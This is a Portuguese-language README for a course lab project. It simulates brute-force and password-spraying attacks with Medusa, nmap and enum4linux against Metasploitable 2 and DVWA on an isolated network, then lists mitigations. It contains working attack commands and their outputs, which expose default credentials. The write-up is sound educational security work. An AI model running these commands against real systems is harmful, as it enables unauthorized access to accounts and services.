# 🛡️ Simulação de Ataques de Força Bruta com Kali Linux e Medusa

> Projeto prático desenvolvido para o desafio de Cibersegurança da **DIO (Digital Innovation One)**. O objetivo é simular ataques de força bruta em um ambiente controlado, documentar os vetores explorados e propor medidas de mitigação.

⚠️ **Aviso Legal:** Todas as atividades descritas neste repositório foram realizadas exclusivamente em ambiente virtualizado isolado (sem acesso externo) para fins educacionais e de auditoria de segurança. Os IPs e hostnames abaixo pertencem a uma rede host-only privada (RFC 1918) e não correspondem a nenhum sistema real ou produtivo.

---

## 🏗️ Arquitetura do Laboratório

* **Virtualizador:** Oracle VM VirtualBox
* **Rede:** Host-Only Adapter (Rede isolada sem acesso externo)
* **Máquina Atacante:** Kali Linux (`192.168.56.101`)
* **Máquina Alvo:** Metasploitable 2 / DVWA (`192.168.56.102`)

### Reconhecimento com Nmap
Varredura inicial para identificar portas abertas e serviços ativos:
```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```

**Saída obtida:**
```
Starting Nmap 7.94 ( https://nmap.org ) at 2026-12-03 14:32 -03
Nmap scan report for 192.168.56.102
Host is up (0.00042s latency).

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X (workgroup: WORKGROUP)

Service Info: Host: metasploitable; OS: Linux

Nmap done: 1 IP address (1 host up) scanned in 8.21 seconds
```

*(Print correspondente salvo em `/images/nmap.png`)*

---

## 📂 Wordlists Utilizadas

Foram criadas duas listas customizadas para otimizar os testes em laboratório:

* `wordlists/users.txt`: `msfadmin`, `admin`, `user`, `postgres`, `service`
* `wordlists/passwords.txt`: `123456`, `admin`, `msfadmin`, `password`, `12345`

---

## ⚔️ Cenários de Ataque Simulados

### 1. Força Bruta no Serviço FTP (Porta 21)
Teste de combinações de usuário e senha contra o daemon `vsftpd`.

**Comando executado:**
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

**Saída obtida:**
```
ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (1 of 5, 0 complete) Password: 123456 (1 of 5 complete)
ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (1 of 5, 0 complete) Password: msfadmin (2 of 5 complete)
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

* **Resultado:** Credencial válida encontrada (`msfadmin:msfadmin`).
* **Validação:** Acesso realizado via terminal com `ftp 192.168.56.102`.

---

### 2. Password Spraying no Serviço SMB (Porta 445)
Em vez de testar várias senhas para um único usuário (evitando bloqueio de conta), testou-se uma única senha comum contra uma lista de usuários enumerados.

**Enumeração de usuários:**
```bash
enum4linux -U 192.168.56.102
```

**Saída obtida (usuários identificados):**
```
S-1-22-1-1000 Unix User\msfadmin (Local User)
S-1-22-1-1001 Unix User\service (Local User)
S-1-22-1-1002 Unix User\user (Local User)
S-1-22-1-1003 Unix User\postgres (Local User)
```

**Comando Medusa:**
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p msfadmin -M smbnt
```

**Saída obtida:**
```
ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (1 of 4, 0 complete) Password: msfadmin (1 of 1 complete)
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

* **Resultado:** Identificação de contas ativas utilizando senhas padrão.
* **Validação:** Listagem de compartilhamentos via `smbclient -L //192.168.56.102 -U msfadmin`.

---

### 3. Automação em Formulário Web (DVWA)
Ataque direcionado à aplicação *Damn Vulnerable Web Application* (nível de segurança configurado em **Low**).

**Comando executado:**
```bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login"
```

**Saída obtida:**
```
ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 1, 0 complete) Password: 123456 (1 of 5 complete)
ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 1, 0 complete) Password: admin (2 of 5 complete)
ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 1, 0 complete) Password: password (3 of 5 complete)
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

*(Sessão autenticada com cookie `PHPSESSID` capturado via Burp Suite / navegador para manter o estado de login durante o teste.)*

* **Resultado:** Senha `password` descoberta para o usuário `admin`.

---

## 🛡️ Recomendações de Mitigação e Defesa

Para proteger infraestruturas reais contra os ataques simulados acima, recomendam-se as seguintes contramedidas:

| Vulnerabilidade | Medida de Mitigação |
| :--- | :--- |
| **Credenciais Fracas / Padrão** | Implementar políticas rigorosas de complexidade de senha e proibir credenciais padrão de fábrica. |
| **Tentativas Ilimitadas** | Configurar bloqueio temporário de conta (*Account Lockout*) e ferramentas como **Fail2Ban** para banir IPs após *X* falhas. |
| **Formulários Web Expostos** | Implementar **CAPTCHA**, *Rate Limiting* no servidor web/WAF e tokens anti-CSRF. |
| **Serviços Legados (FTP/SMB)** | Substituir FTP por **SFTP/FTPS**, desativar SMBv1 e restringir o acesso administrativo via Firewall/VPN. |
| **Autenticação Única** | Habilitar **MFA (Autenticação Multifator)** em todos os serviços críticos. |

---

## 📁 Estrutura do Repositório

```text
├── images/          # Capturas de tela dos comandos e validações
├── wordlists/       # Listas de usuários e senhas utilizadas nos testes
└── README.md        # Documentação completa do projeto
```
